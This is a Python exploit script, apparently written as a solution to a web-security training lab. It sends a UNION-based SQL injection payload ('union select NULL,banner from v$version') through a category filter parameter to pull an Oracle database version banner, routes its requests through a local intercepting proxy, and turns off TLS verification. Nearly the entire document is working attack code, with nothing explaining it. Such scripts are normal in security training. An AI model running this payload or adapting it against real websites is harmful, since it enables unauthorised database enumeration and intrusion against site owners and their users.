import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def sqli_oracle_version(s,url):
	path="/filter?category=Pets"
	payload="' union select NULL,banner from v$version-- -"
	payload_enc=urllib.parse.quote(payload)
	print(payload_enc)
	r=s.get(url+path+payload_enc,verify=False,proxies=proxies)
	print(r.text)
	soup=BeautifulSoup(r.text,'html.parser')
	version=soup.find(string=re.compile(r".*Oracle\sDatabase.*"))
	print(version)
	if version:
		print(f"[+] Congratulations Sqli payload was successful and the version is {version}")
	else:
		print("[+] Payload was not successful")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	sqli_oracle_version(s,url)
